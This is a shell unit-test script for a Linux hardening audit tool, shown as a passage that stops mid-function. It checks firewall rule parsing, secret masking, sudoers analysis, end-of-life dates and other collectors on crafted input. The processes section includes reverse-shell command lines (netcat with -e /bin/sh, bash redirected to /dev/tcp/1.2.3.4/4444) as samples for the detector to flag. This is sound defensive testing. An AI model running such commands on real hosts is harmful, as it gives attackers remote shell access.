#!/bin/sh
# HardenAudit for Linux - unit tests of the collectors and of the report writer on crafted input.
# Nothing on the host is changed: fake commands are placed in a temporary folder.
#
#   sh tests/run_tests.sh                     with the default sh and awk
#   busybox sh tests/run_tests.sh             another shell
#   HA_TEST_AWK="busybox awk" sh tests/...    another awk (gawk, mawk, "busybox awk")
#   HA_TEST_ROOT=/path/to/other/copy sh ...   test another version of the tool
set -u
HERE=${HA_TEST_ROOT:-$(cd "$(dirname "$0")/.." && pwd)}
LC_ALL=C; export LC_ALL
TT=$(mktemp -d) || exit 1
trap 'rm -rf "$TT"' EXIT
N=0; BAD=0
BASE_PATH=$PATH; PATH_ORIG=$PATH
if [ -n "${HA_TEST_AWK:-}" ]; then
    mkdir -p "$TT/awkbin"; printf '#!/bin/sh\nexec %s "$@"\n' "$HA_TEST_AWK" > "$TT/awkbin/awk"; chmod +x "$TT/awkbin/awk"; BASE_PATH="$TT/awkbin:$PATH"
fi
PATH=$BASE_PATH; export PATH

ok()   { N=$((N + 1)); }
bad()  { N=$((N + 1)); BAD=$((BAD + 1)); printf 'FAIL  %s\n' "$1"; [ $# -lt 2 ] || printf '      %s\n' "$(printf '%s' "$2" | tr '\n\001' '  ' | cut -c1-240)"; }
eq()   { if [ "$2" = "$3" ]; then ok; else bad "$1" "expected [$2] got [$3]"; fi; }
has()  { case "$2" in *"$3"*) ok ;; *) bad "$1" "[$3] not in: $(printf '%s' "$2" | cut -c1-300)" ;; esac; }
hasnt() { case "$2" in *"$3"*) bad "$1" "[$3] found in: $(printf '%s' "$2" | cut -c1-300)" ;; *) ok ;; esac; }

# a fresh working folder and the variables that the main script sets
setup() {
    W=$(mktemp -d "$TT/w.XXXXXX"); PATH=$BASE_PATH
    IS_ROOT=1; UI=0; QUICK=0; STALE_DAYS=45; ASSUME_HOST=1; NO_LYNIS=1; PSEUDO=0; PLAIN=1; AWK_STRFTIME=no; UID_MIN=1000
    INIT=other; CONTAINER=""; KERNEL=6.8.0-1-generic; ROLE=Server; GRAPHICAL=0; PKG=dpkg; UPD=none; EVENT_DAYS=7; EVENT_MAX=300000; FS_TIMEOUT=60; LYNIS_TIMEOUT=10
    OS_ID=ubuntu; OS_VER=24.04; OS_NAME=Ubuntu; OS_PRETTY="Ubuntu 24.04"; HOSTNAME_S=srv; MAPF=""
    for _tf in errors procs pkgs fwd agents ports sudoers fwprod; do : > "$W/$_tf.tsv"; done
    mkdir -p "$W/bin"
}
fake() { cat > "$W/bin/$1"; chmod +x "$W/bin/$1"; PATH="$W/bin:$BASE_PATH"; hash -r 2>/dev/null; }

W=$TT; HA_DEBUG=0
for _l in common ui collect extra baseline findings lynis report; do
    # shellcheck disable=SC1090
    . "$HERE/lib/$_l.sh"
done
real_have() { command -v "$1" >/dev/null 2>&1; }

# ------------------------------------------------------------------ firewall and ports
# listeners: proto, address (hex as in /proc/net), port -> verdict of the awk block of collect_ports
FWONLY=""
have() { case " $FWONLY " in *" $1 "*) return 0 ;; esac; case "$1" in ufw|firewall-cmd|nft|iptables|ip6tables) return 1 ;; esac; real_have "$1"; }
verdict() {  # proto address port
    awk -F '\t' -v p="$1" -v a="$2" -v n="$3" '$1==p && $2==a && $3==n { print $11 "|" $10 }' "$W/ports.tsv"
}
listeners() {  # builds ports.tsv from "PROTO ADDR PORT" lines through the real evaluation
    _w=$(printf '%s\n' "$1"); : > "$W/ports.raw"
    printf '%s\n' "$_w" | while read -r _p _a _n; do printf '%s\t%s\t%s\t0\n' "$_p" "$_a" "$_n"; done > "$W/wanted"
    # collect_ports reads /proc/net: only its first part is replaced
    sed -n '/^collect_ports() {/,/^}/p' "$HERE/lib/collect.sh" | awk '/for _pf in tcp tcp6 udp udp6/ { skip=1 } !skip { print } skip && /^    done$/ { skip=0; print "    cat \"$W/wanted\" > \"$W/ports.raw\"" }' | sed 's/^collect_ports()/collect_ports_t()/' > "$W/cp.sh"
    # shellcheck disable=SC1091
    . "$W/cp.sh"; collect_ports_t
}
ALLP='TCP 0.0.0.0 22
TCP :: 22
TCP 0.0.0.0 2222
TCP 0.0.0.0 80
TCP 0.0.0.0 443
TCP 0.0.0.0 8080
UDP 0.0.0.0 8080
TCP 0.0.0.0 6003
TCP 0.0.0.0 6010
TCP 0.0.0.0 5432
TCP 0.0.0.0 9000
UDP 0.0.0.0 53
TCP 0.0.0.0 3306
TCP 127.0.0.1 6379
TCP 0.0.0.0 23
TCP 10.0.0.5 8443
TCP 10.0.0.6 8443
TCP 0.0.0.0 7000
TCP 0.0.0.0 7001
TCP :: 9443'
setup; FWONLY="ufw"
fake ufw <<'X'
#!/bin/sh
cat <<'U'
Status: active
Logging: on (low)
Default: deny (incoming), allow (outgoing), disabled (routed)
New profiles: skip

To                         Action      From
--                         ------      ----
22/tcp                     ALLOW IN    Anywhere                   # ssh; admin
2222/tcp                   LIMIT IN    Anywhere                  
80,443/tcp                 ALLOW IN    Anywhere                  
8080                       ALLOW IN    10.0.0.0/8                
6000:6007/tcp              ALLOW IN    Anywhere                  
23/tcp                     DENY IN     Anywhere                  
23/tcp                     ALLOW IN    Anywhere                  
3306/tcp                   DENY IN     203.0.113.7               
3306/tcp                   ALLOW IN    Anywhere                  
10.0.0.5 8443/tcp          ALLOW IN    Anywhere                  
7000/tcp                   DENY IN     203.0.113.7               
7001/tcp on eth0           ALLOW IN    Anywhere                  
Web Test Full              ALLOW IN    Anywhere                  
5432/tcp                   ALLOW OUT   Anywhere                  
22/tcp (v6)                ALLOW IN    Anywhere (v6)             
9443/tcp (v6)              ALLOW IN    Anywhere (v6)             

U
X
# application profile seen by ufw
listeners "$ALLP"
printf 'Web Test Full\t9000/tcp|53/udp\n' > "$W/ufw.apps"
if command -v ufw_ports >/dev/null 2>&1; then
    ufw_ports "$W/ufw.apps" "$W/ufw.rules" > "$W/up.tsv"; _u=$(awk -F '\t' '{ print $1 "/" $2 "-" $3 "/" $4 }' "$W/up.tsv" | tr '\n' ' ')
    has "ufw application profile, tcp" "$_u" "tcp/9000-9000/allow"; has "ufw application profile, udp" "$_u" "udp/53-53/allow"
else bad "ufw_ports missing"; fi
for _c in "TCP 0.0.0.0 22 true" "TCP :: 22 true" "TCP 0.0.0.0 2222 true" "TCP 0.0.0.0 80 true" "TCP 0.0.0.0 443 true" "TCP 0.0.0.0 8080 true" "UDP 0.0.0.0 8080 true" \
          "TCP 0.0.0.0 6003 true" "TCP 0.0.0.0 6010 false" "TCP 0.0.0.0 5432 false" "TCP 127.0.0.1 6379 false" "TCP 0.0.0.0 23 false" "TCP 0.0.0.0 3306 true" \
          "TCP 10.0.0.5 8443 true" "TCP 10.0.0.6 8443 false" "TCP 0.0.0.0 7000 false" "TCP 0.0.0.0 7001 true" "TCP :: 9443 true"; do
    # shellcheck disable=SC2086
    set -- $_c; _v=$(verdict "$1" "$2" "$3"); eq "ufw: $1 $2 port $3 reachable=$4" "$4" "${_v%%|*}"
done
has "ufw: verdict names the rule" "$(verdict TCP 0.0.0.0 22)" "allowed by ufw: 22/tcp ALLOW IN Anywhere"
has "ufw: explicit deny named" "$(verdict TCP 0.0.0.0 23)" "Blocked - by ufw rule"
# default allow policy: an explicit deny still closes the port
setup; FWONLY="ufw"
fake ufw <<'X'
#!/bin/sh
printf 'Status: active\nDefault: allow (incoming), allow (outgoing)\n\nTo  Action  From\n--  ------  ----\n23/tcp                     REJECT IN   Anywhere\n'
X
listeners "TCP 0.0.0.0 23
TCP 0.0.0.0 80"
eq "ufw default allow: rejected port" false "$(verdict TCP 0.0.0.0 23 | cut -d'|' -f1)"; eq "ufw default allow: other port" true "$(verdict TCP 0.0.0.0 80 | cut -d'|' -f1)"
# /etc/ufw/user.rules tuples (read without root)
if command -v ufw_ports >/dev/null 2>&1; then
    setup; : > "$W/a"; cat > "$W/r" <<'X'
allow tcp 22 0.0.0.0/0 any 0.0.0.0/0 in
limit tcp 2222 0.0.0.0/0 any 0.0.0.0/0 in
allow tcp 80,443 0.0.0.0/0 any 0.0.0.0/0 Nginx%20Full - in
allow any 53 0.0.0.0/0 any 0.0.0.0/0 in
deny tcp 23 0.0.0.0/0 any 203.0.113.7 in
allow tcp 25 0.0.0.0/0 any 0.0.0.0/0 out
allow tcp 22 ::/0 any ::/0 in
X
    eq "ufw tuples" "tcp/22-22/allow/4 tcp/2222-2222/allow/4 tcp/80-80/allow/4 tcp/443-443/allow/4 tcp/53-53/allow/4 udp/53-53/allow/4 tcp/22-22/allow/6 " "$(ufw_ports "$W/a" "$W/r" | awk -F '\t' '{ print $1 "/" $2 "-" $3 "/" $4 "/" $5 }' | tr '\n' ' ')"
fi
# firewalld
setup; FWONLY="firewall-cmd"; svc_active() { [ "$1" = firewalld ]; }
fake firewall-cmd <<'X'
#!/bin/sh
cat <<'U'
public (active)
  target: default
  interfaces: eth0
  sources: 
  services: dhcpv6-client
  ports: 8000-8100/tcp 53/udp 9090/tcp
  forward: yes
  rich rules: 
	rule family="ipv4" source address="10.0.0.0/8" port port="5432" protocol="tcp" accept
	rule family="ipv4" source address="203.0.113.7" port port="9090" protocol="tcp" reject
	rule port port="8050" protocol="tcp" drop
U
X
listeners "TCP 0.0.0.0 8000
TCP 0.0.0.0 8099
TCP 0.0.0.0 8101
TCP 0.0.0.0 8050
TCP 0.0.0.0 5432
TCP :: 5432
TCP 0.0.0.0 9090
UDP 0.0.0.0 53
TCP 0.0.0.0 3306"
for _c in "TCP 0.0.0.0 8000 true" "TCP 0.0.0.0 8099 true" "TCP 0.0.0.0 8101 false" "TCP 0.0.0.0 8050 false" "TCP 0.0.0.0 5432 true" "TCP 0.0.0.0 9090 true" "UDP 0.0.0.0 53 true" "TCP 0.0.0.0 3306 false"; do
    # shellcheck disable=SC2086
    set -- $_c; _v=$(verdict "$1" "$2" "$3"); eq "firewalld: $1 port $3 reachable=$4" "$4" "${_v%%|*}"
done
svc_active() { return 1; }
# nftables: chain without rules (Docker host), with rules, with policy drop
nftcase() { setup; FWONLY="nft iptables"; printf '#!/bin/sh\necho "-P INPUT ACCEPT"\n' | fake iptables; { echo '#!/bin/sh'; echo "cat <<'U'"; cat; echo U; } | fake nft; PATH="$W/bin:$BASE_PATH"; collect_firewall; }
nftcase <<'X'
table ip filter {
	chain INPUT {
		type filter hook input priority filter; policy accept;
	}
	chain FORWARD {
		type filter hook forward priority filter; policy drop;
		counter packets 0 bytes 0 jump DOCKER-USER
	}
}
X
eq "nftables: empty input chain is not a firewall" "no" "$FW_ACTIVE"
nftcase <<'X'
table inet filter {
	chain input {
		type filter hook input priority filter; policy drop;
	}
}
X
eq "nftables: policy drop is active" "yes deny" "$FW_ACTIVE $FW_DEFAULT_IN"
nftcase <<'X'
table inet filter {
	chain input {
		type filter hook input priority filter; policy accept;
		tcp dport 22 accept
	}
}
X
eq "nftables: rules with policy accept" "yes allow" "$FW_ACTIVE $FW_DEFAULT_IN"
have() { real_have "$1"; }

# ------------------------------------------------------------------ processes
setup
S1=$(printf '\001')
_pid=100
pr() {  # NAME ARG... : one process, arguments as in /proc/<pid>/cmdline
    _pid=$((_pid + 1)); _nm=$1; _ar=""; for _x in "$@"; do _ar="$_ar${_ar:+$S1}$_x"; done
    rec "$W/procs.tsv" "$_pid" "$_nm" "/usr/bin/$_nm" 0 "" "$_ar" 1 1000 1700000000 no S no no
}
SEC=Sup3rS3cret
pr sshpass -p $SEC ssh root@h;            pr sshpass -p$SEC ssh root@h
pr curl -u admin:$SEC https://h/x;        pr curl -sSu "admin:$SEC" https://h/x;     pr curl --user=admin:$SEC https://h
pr curl -H "Authorization: Bearer $SEC" https://h; pr curl -H "X-Api-Key: $SEC" https://h; pr curl -b "sid=$SEC" https://h
pr redis-cli -h db -a $SEC monitor;       pr ldapsearch -x -D cn=a -w $SEC -b dc=x;  pr ldapsearch -xw "$SEC" -b dc=x
pr smbclient //s/share -U "user%$SEC";    pr mount.cifs //s/x /m -o "username=u,password=$SEC,uid=1"
pr mysql -uroot -p$SEC db;                pr mysqldump --password=$SEC db;           pr mysql --password $SEC db
pr docker run -e "DB_PASSWORD=$SEC" img;  pr docker login -u u -p $SEC reg;          pr mongosh "mongodb://admin:p@${SEC}@db/x"
pr psql "host=h password=$SEC dbname=x";  pr app "--password=$SEC with spaces $SEC"; pr app --token "$SEC" run
pr sh -c "sshpass -p $SEC ssh root@h && curl -u a:$SEC https://h"; pr bash -c "curl -H 'Authorization: Bearer $SEC' https://h"
pr app "{\"user\":\"a\",\"password\":\"$SEC x$SEC\"}"; pr wget "https://h/p?user=a&token=$SEC&x=1"; pr git clone "https://ghp_abcdefghijklmnopqrstuvwxyz$SEC@github.com/a/b"
pr openssl pkcs12 -passin "pass:$SEC";    pr snmpwalk -v2c -c $SEC h;                pr sudo mysql -p$SEC;     pr java "-Ddb.password=$SEC" -jar x.jar
pr redis-server "redis://:$SEC@h:6379";   pr plink -pw $SEC h;                       pr sqlplus "scott/$SEC@db"; pr env "PGPASSWORD=$SEC,x$SEC" psql
_from=$(wc -l < "$W/procs.tsv" | tr -d ' ')
pr ssh -i /root/.ssh/id_ed25519 backup@h; pr rsync -avz -e ssh /data backup@h:/data; pr autossh -M 0 -i /k h; pr docker run -p 80:80 nginx; pr nc -zv h 443
pr nginx "nginx: master process /usr/sbin/nginx -g daemon on;"; pr sleep 100; pr curl https://h/a@b
pr bash -i; pr sh -i; pr nc -lvp 4444 -e /bin/sh; pr nc.traditional -lvpe /bin/sh; pr bash -c "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"
_t=$W/procs.tsv; redact_procs
_leak=$(grep "$SEC" "$_t" | awk -F '\t' '{ print $6 }' | head -5)
eq "secrets masked in command lines" "" "$_leak"
_all=$(awk -F '\t' '{ print $6 }' "$_t")
has "curl keeps the user name" "$_all" "curl -u admin:*** https://h/x"; has "mysql form kept" "$_all" "mysql -uroot -p*** db"; has "cifs keeps the other options" "$_all" "username=u,password=***"
has "URL keeps user and host" "$_all" "mongodb://admin:***@db/x"; has "docker -p is a port, not a password" "$_all" "docker run -p 80:80 nginx"
has "ordinary command untouched" "$_all" "ssh -i /root/.ssh/id_ed25519 backup@h"; has "nginx title untouched" "$_all" "nginx: master process /usr/sbin/nginx -g daemon on;"
has "URL without secret untouched" "$_all" "curl https://h/a@b"; hasnt "no separator left" "$_all" "$S1"
PKG=none; collect_processes_view
flag() { awk -F '\t' -v c="$1" 'index($14, c)==1 { print $15; exit }' "$W/proc_view.tsv"; }
for _c in "ssh -i /root" "rsync -avz -e ssh" "autossh -M" "nc -zv" "sleep 100" "docker run -p"; do eq "not a reverse shell: $_c" "" "$(flag "$_c")"; done
for _c in "bash -i" "sh -i" "nc -lvp 4444 -e" "nc.traditional -lvpe" "bash -c bash -i >& /dev/tcp"; do has "reverse shell: $_c" "$(flag "$_c")" "reverse-shell"; done
# a kernel thread has no executable: it is not auditd
setup; rec "$W/procs.tsv" 2 kthreadd "" 0 "" "" 0 0 0 no S no yes
_re=$(sed -n 's/^auditd;Kernel audit;\([^;]*\);.*/\1/p' "$HERE/lib/collect.sh")
if proc_running "$_re"; then bad "auditd pattern matches a kernel thread"; else ok; fi

# ------------------------------------------------------------------ SSH events
setup; INIT=systemd
fake journalctl <<'X'
#!/bin/sh
echo "$*" > "$(dirname "$0")/args"
n=0; while [ $n -lt 30 ]; do echo "2026-12-23T10:00:$((10 + n))+0000 srv sshd-session[$n]: Failed password for root from 203.0.113.9 port 4000 ssh2"; n=$((n + 1)); done
echo "2026-12-23T10:01:00+0000 srv sshd[7]: Invalid user bob from 203.0.113.8 port 4000"
echo "2026-12-23T10:02:00+0000 srv sshd-session[9]: Accepted publickey for bob from 10.0.0.1 port 4000 ssh2"
X
collect_coverage
eq "sshd-session: successful logons" 1 "$(awk -F '\t' '$3 ~ /logon \(success\)/ { print $5 }' "$W/coverage.tsv")"
eq "sshd-session: failed logons" 31 "$(awk -F '\t' '$3 ~ /logon \(failure\)/ { print $5 }' "$W/coverage.tsv")"
has "journal: newest events kept" "$(cat "$W/bin/args" 2>/dev/null)" "-n 300000"
_fre=$(sed -n "s/^    _bf=\$(grep -cE '\([^']*\)'.*/\1/p" "$HERE/lib/findings.sh"); eq "HA-5011 counts sshd-session" 31 "$(grep -cE "$_fre" "$W/events.txt")"

# ------------------------------------------------------------------ sudoers
setup
cat > "$W/sudoers.in" <<'X'
Defaults env_reset
User_Alias ADMINS = carol, %dba : OPS = dave
root ALL=(ALL:ALL) ALL
%sudo ALL=(ALL:ALL) ALL
%devops ALL=(ALL:ALL) NOPASSWD: ALL   # deployment
alice, bob ALL=(ALL) ALL
ADMINS ALL=(ALL) ALL
OPS ALL=(root) ALL
erin ALL=(postgres) ALL
%tabs	ALL=(ALL:ALL)	NOPASSWD:	ALL
gina		ALL = (ALL)	ALL
%limited ALL=(ALL) /usr/bin/systemctl restart nginx
%#2600 ALL=(ALL) ALL
"%domain admins" ALL=(ALL) ALL
%corp\ admins ALL=(ALL) ALL
frank ALL=(ALL) \
    ALL
%denylist ALL=(ALL) ALL, !/usr/bin/passwd root
%tagged ALL=(ALL) /bin/ls, NOPASSWD: ALL
Cmnd_Alias WEB = /bin/systemctl restart nginx, \
    /bin/systemctl reload nginx
#3000 ALL=(ALL) ALL
# 3001 ALL=(ALL) ALL is only a comment
@includedir @INC@
X
mkdir -p "$W/inc"; echo '%spaced ALL=(ALL) ALL' > "$W/inc/with space"; echo '%dotted ALL=(ALL) ALL' > "$W/inc/a.bak"; printf '@include sub\n' > "$W/inc/more"; printf '%%nested ALL=(ALL) ALL' > "$W/inc/sub"
sed "s#@INC@#$W/inc#" "$W/sudoers.in" > "$W/sudoers.in2"; mv "$W/sudoers.in2" "$W/sudoers.in"
printf 'root:x:0:\nsudo:x:27:\ndevops:x:2500:\ngid2600:x:2600:\n' > "$W/group"
sed -n '/^    : > "$W\/sudoers.lst"/,/^    sudo_admins/p' "$HERE/lib/collect.sh" | sed -e "s#/etc/sudoers#$W/sudoers.in#g; s#^    sudo_admins.*#    sudo_admins \"$W/group\"#" > "$W/su.sh"
# shellcheck disable=SC1091
. "$W/su.sh"; command -v sudo_admins >/dev/null 2>&1 && sudo_admins "$W/group"
_a=$(sort "$W/sudo_admins.tsv" 2>/dev/null | tr '\t\n' ': ')
for _c in "group:sudo" "group:devops" "group:dba" "group:gid2600" "group:domain admins" "group:corp admins" "group:tabs" "user:gina" "user:root" "user:alice" "user:bob" "user:carol" "user:dave" "user:frank" "user:#3000" "group:denylist" "group:tagged" "group:spaced" "group:nested"; do has "administrator: $_c" "$_a" "$_c"; done
for _c in erin limited ADMINS dotted systemctl 3001; do hasnt "not an administrator: $_c" "$_a" "$_c"; done
eq "NOPASSWD rule written with tabs" "yes yes" "$(awk -F '\t' '$2=="%tabs" { print $4 " " $5 }' "$W/sudoers.tsv")"
eq "NOPASSWD rule read" "yes" "$(awk -F '\t' '$2=="%devops" { print $4 }' "$W/sudoers.tsv")"

# ------------------------------------------------------------------ SUID / SGID
if [ "$(id -u)" = 0 ] && real_have find; then
    setup; mkdir "$W/fs"; for _m in 4755 2755 6755 0755 1755; do cp /bin/sh "$W/fs/f$_m"; chmod "$_m" "$W/fs/f$_m"; done
    _sre=$(sed -n 's/.*\$4 ~ \/regular\/ && (\$1 ~ \/\(\^\[[^/]*\)\/).*/\1/p' "$HERE/lib/collect.sh" | head -1)
    eq "SUID and SGID modes selected" "f2755 f4755 f6755 " "$(find "$W/fs" -type f -exec stat -c '%a %n' {} \; | awk -v re="$_sre" '$1 ~ re { sub(/.*\//, "", $2); print $2 }' | sort | tr '\n' ' ')"
fi

# ------------------------------------------------------------------ kernel and updates
kn() {  # RUNNING "boot files" "module folders" -> newest
    setup; KERNEL=$1; mkdir -p "$W/boot" "$W/mod"; for _x in $2; do : > "$W/boot/$_x"; done; for _x in $3; do mkdir -p "$W/mod/$_x"; done
    KERNEL_NEWEST=missing; kernel_newest "$W/boot" "$W/mod" 2>/dev/null; echo "$KERNEL_NEWEST"
}
eq "Alpine, current kernel" "6.12.60-0-lts" "$(kn 6.12.60-0-lts "vmlinuz-lts" "6.12.60-0-lts")"
eq "Alpine, updated since boot" "6.12.61-0-lts" "$(kn 6.12.60-0-lts "vmlinuz-lts" "6.12.61-0-lts")"
eq "Arch, two flavours" "6.18.1-arch1-1" "$(kn 6.18.1-arch1-1 "vmlinuz-linux vmlinuz-linux-lts" "6.12.9-1-lts 6.18.1-arch1-1")"
eq "Ubuntu, newer kernel installed" "6.8.0-91-generic" "$(kn 6.8.0-90-generic "vmlinuz-6.8.0-90-generic vmlinuz-6.8.0-91-generic" "")"
eq "Fedora, rescue image ignored" "6.17.8-300.fc43.x86_64" "$(kn 6.17.8-300.fc43.x86_64 "vmlinuz-6.17.8-300.fc43.x86_64 vmlinuz-0-rescue-abc" "")"
eq "no kernel image (container, WSL)" "" "$(kn 6.6.0-x "" "")"
dnfcase() {  # SECURITY_LINES ALL_LINES
    setup; UPD=dnf; PKG=rpm; CONTAINER=docker; printf '%s\n' "$1" > "$W/sec"; printf '%s\n' "$2" > "$W/all"
    fake dnf <<'X'
#!/bin/sh
d=$(dirname "$0")/..
case "$*" in *check-update*) echo "openssl.x86_64   3.2.2-7.el9   baseos"; exit 100 ;; *--security*) cat "$d/sec" ;; *--all*) cat "$d/all" ;; *) exit 1 ;; esac
X
    printf '#!/bin/sh\nexit 0\n' | fake rpm; PATH="$W/bin:$BASE_PATH"; collect_updates; echo "$UPD_SEC_KNOWN/$UPD_PENDING/$UPD_SECURITY"
}
eq "dnf: repositories without advisories" "no/1/" "$(dnfcase "" "")"
eq "dnf: advisories exist, none pending" "yes/1/0" "$(dnfcase "" "RHBA-1 bugfix bash-5.1-1.el9.x86_64")"
eq "dnf: security update pending" "yes/1/1" "$(dnfcase "RHSA-1 Important/Sec. openssl-1:3.2.2-7.el9.x86_64" "x")"

# ------------------------------------------------------------------ end-of-life tables
eol() { OS_ID=$1; OS_VER=$2; OS_NAME=${3:-x}; eol_info; }
for _c in "ubuntu 26.04 2031-05-29" "ubuntu 26.10 2027-07-15" "centos 10 2030-05-31" "sles 15.7 2031-07-31" "sles 16.0 2027-11-30" "alpine 3.24.4 2028-06-01" "alpine 3.25.1 2028-11-01" "fedora 37 2023-12-05" "ol 7 2024-12-31" "ol 9 2032-06-30" "sles 12.3 2019-06-30" "sles 12 2016-06-30" "sles 15.1 2021-01-31" "opensuse-leap 15.4 2023-12-07" "ubuntu 22.10 2023-07-20" "raspbian 12 2028-06-30" "alpine 3.9.6 2020-11-01" "linuxmint 27 2031-04-30" "amzn 2018.03 2023-12-31" "eurolinux 9 2024-11-03" "fedora 43 2026-12-02" "fedora 45 2027-12-08" "debian 13 2030-06-30" "rhel 9.6 2032-05-31"; do
    # shellcheck disable=SC2086
    set -- $_c; has "end of life $1 $2" "$(eol "$1" "$2")" "$3;"
done
for _c in "PHP:8.5=2029-12-31" "PHP:8.6=2030-12-31" "Python:3.14=2030-10-31" "Node.js:25=2026-06-01" "Node.js:26=2029-04-30" "PostgreSQL:18=2030-11-14" "MySQL:9.1=2025-01-21" "MySQL:9.7=2034-04-30" "MariaDB:10.9=2023-08-22" "MariaDB:10.10=2023-11-17" "MariaDB:10.11=2028-02-16" "MariaDB:11.8=2028-06-04" "MariaDB:12.3=2029-06-12" "MariaDB:5.5=2020-04-11" "PHP:5.3=2014-08-14" "Python:3.4=2019-03-18" "Python:3.10=2026-10-01" "Node.js:8=2019-12-31" "Node.js:21=2024-06-01" "PostgreSQL:9.4=2020-02-13" "MySQL:26.7=2026-10-20" "Apache httpd:2.0=2013-07-10" "Apache httpd:2.4=supported" "Apache Tomcat:10.1=supported" "PHP:7.4=2022-11-28"; do
    _k=${_c%%=*}; eq "end of life $_k" "${_c#*=}" "$(sw_eol_date "${_k%%:*}" "${_k#*:}")"
done

# ------------------------------------------------------------------ log forwarding (HA-5005)
siem() {  # fwd rows on stdin -> severity|result
    setup; cat > "$W/fwd.tsv"; printf '%s' "${1:-}" > "$W/agents.tsv"
    awk '/^    # a forwarder counts/ || /^    _fw=\$\(awk/ { on=1 } on { print } on && /else _sev=High; _r="No remote syslog/ { exit }' "$HERE/lib/findings.sh" > "$W/f.sh"
    # shellcheck disable=SC1091
    . "$W/f.sh"; echo "$_sev|$_r"
}
eq "SIEM: stopped agent" High "$(printf 'Filebeat\tno\t/etc/filebeat/filebeat.yml\t10.0.0.9:9200\tParsed\n' | siem | cut -d'|' -f1)"
eq "SIEM: running, no destination" Low "$(printf 'Filebeat\tyes\t/etc/filebeat/filebeat.yml\tnot found in this file\tParsed\n' | siem "$(printf 'Filebeat\tLog forwarder / SIEM\tRunning\t/etc/filebeat')" | cut -d'|' -f1)"
eq "SIEM: running with a destination" Passed "$(printf 'rsyslog\tyes\t/etc/rsyslog.conf\t@@10.0.0.9:514\tRemote target configured\n' | siem | cut -d'|' -f1)"
eq "SIEM: agent without readable configuration" Passed "$(: | siem "$(printf 'Elastic Agent\tLog forwarder / SIEM\tRunning\t/opt/Elastic/Agent')" | cut -d'|' -f1)"
eq "SIEM: nothing" High "$(: | siem | cut -d'|' -f1)"

# ------------------------------------------------------------------ SUID / SGID scan
setup
awk 'BEGIN { for (i=0;i<20500;i++) print "666\troot\troot\tregular file\t/srv/f" i
    print "4755\troot\troot\tregular file\t/usr/local/bin/backdoor"; print "2755\troot\tmail\tregular file\t/usr/bin/x y"
    print "2775\troot\troot\tdirectory\t/srv/d"; print "1777\troot\troot\tdirectory\t/tmp" }' > "$W/scan.raw"
eq "SUID programs kept after 20,000 world-writable files" "4755 root root /usr/local/bin/backdoor|2755 root mail /usr/bin/x y|" \
    "$(suid_list "$W/scan.raw" 2>/dev/null | tr '\t\n' ' |')"

# ------------------------------------------------------------------ apt security repository (PKGS-7388)
aptsrc() {  # FILE_NAME CONTENT [MIRROR_LIST_CONTENT] -> file found, relative to the apt folder
    setup; mkdir -p "$W/apt/sources.list.d"; echo '# moved' > "$W/apt/sources.list"; printf '%s\n' "${3:-}" > "$W/m.list"
    printf '%s\n' "$2" | sed "s#@M@#$W/m.list#" > "$W/apt/$1"; apt_security_source "$W/apt" | sed "s#^$W/apt/##"
}
D822='Types: deb deb-src
URIs: %s
Suites: %s
Components: main'
# shellcheck disable=SC2059
d822() { printf "$D822" "$1" "$2"; }
S=sources.list.d/debian.sources
eq "apt: mirror+file, security suite" "$S" "$(aptsrc $S "$(d822 mirror+file:///etc/apt/mirrors/debian-security.list trixie-security)")"
eq "apt: mirror+file, found in the mirror list" "$S" "$(aptsrc $S "$(d822 mirror+file://@M@ stable)" https://deb.debian.org/debian-security)"
eq "apt: mirror+file without security" "" "$(aptsrc $S "$(d822 mirror+file://@M@ 'trixie trixie-updates')" https://deb.debian.org/debian)"
eq "apt: mirror list line commented out" "" "$(aptsrc $S "$(d822 mirror+file://@M@ stable)" '# https://deb.debian.org/debian-security')"
eq "apt: deb822 without mirror" "$S" "$(aptsrc $S "$(d822 http://deb.debian.org/debian-security trixie-security)")"
eq "apt: second stanza, suites on several lines" "$S" "$(aptsrc $S "$(d822 http://a/debian trixie; printf '\n\nTypes: deb\nURIs: http://a/ubuntu\nSuites:\n noble\n noble-security\n')")"
eq "apt: stanza disabled" "" "$(aptsrc $S "$(printf 'Enabled: no\n'; d822 http://deb.debian.org/debian-security trixie-security)")"
eq "apt: ESM alone is not the security repository" "" "$(aptsrc $S "$(d822 https://esm.ubuntu.com/infra/ubuntu noble-infra-security)")"
eq "apt: one-line format with options" sources.list "$(aptsrc sources.list 'deb [arch=amd64 signed-by=/k.gpg] http://a/debian bookworm-security main')"
eq "apt: one-line format, deb-src only" "" "$(aptsrc sources.list 'deb-src http://a/debian bookworm-security main')"

# ------------------------------------------------------------------ console animation
# TERM can be lost when a step ends at once: the spinner must stop anyway (the run then never ended)
setup
(   UI=1; UI_COLS=80; UI_MS=0; C_A=""; C_R=""; C_D=""; C_T=""; G_DONE=+; G_DOT=.
    _ui_spin() { trap '' TERM; echo ready > "$W/ready"; _j=0; while [ $_j -lt 10 ]; do sleep 1; _j=$((_j + 1)); done; echo late > "$W/late"; }
    ui_step Shares; while [ ! -s "$W/ready" ]; do sleep 1; done; ui_done ) > /dev/null 2>&1
eq "spinner stopped when TERM is lost" "" "$(cat "$W/late" 2>/dev/null)"

setup; printf 'Runtimes\tNode.js\t8.17.0\nRuntimes\tPHP\t5.6.40\n' > "$W/app_comp.tsv"; printf 'Apache httpd\t2.4.66\n' > "$W/app_web.tsv"; printf 'PostgreSQL\t9.6.24\n' > "$W/app_db.tsv"
collect_sw_eol 2>/dev/null; eq "end of life rows" "Node.js 2019-12-31 End of life|PHP 2018-12-31 End of life|PostgreSQL 2021-11-11 End of life|Apache httpd not announced Supported|" "$(awk -F '\t' '{ printf "%s %s %s|", $1, $4, $5 }' "$W/sweol.tsv")"

# ------------------------------------------------------------------ odd but valid configuration files
setup; printf "NAME='Odd OS'\nID='ubuntu'\nVERSION_ID=24.04\nPRETTY_NAME=\"It's 24.04\"\n" > "$W/osr"
sed -n '/^osr() /p' "$HERE/lib/collect.sh" | sed "s#/etc/os-release#$W/osr#g; s/^osr()/osr_t()/" > "$W/o.sh"
# shellcheck disable=SC1091
. "$W/o.sh"; eq "os-release: quotes of both kinds" "ubuntu|24.04|It's 24.04" "$(osr_t ID)|$(osr_t VERSION_ID)|$(osr_t PRETTY_NAME)"
shares() {  # runs collect_shares on $W/exports and $W/smb.conf
    sed -n '/^collect_shares() {/,/^}/p' "$HERE/lib/collect.sh" | sed "s#/etc/samba/smb.conf#$W/smb.conf#; s#/etc/exports.d#$W/none#; s#/etc/exports#$W/exports#; s/have testparm/false/; s/^collect_shares()/collect_shares_t()/" > "$W/sh.sh"
    # shellcheck disable=SC1091
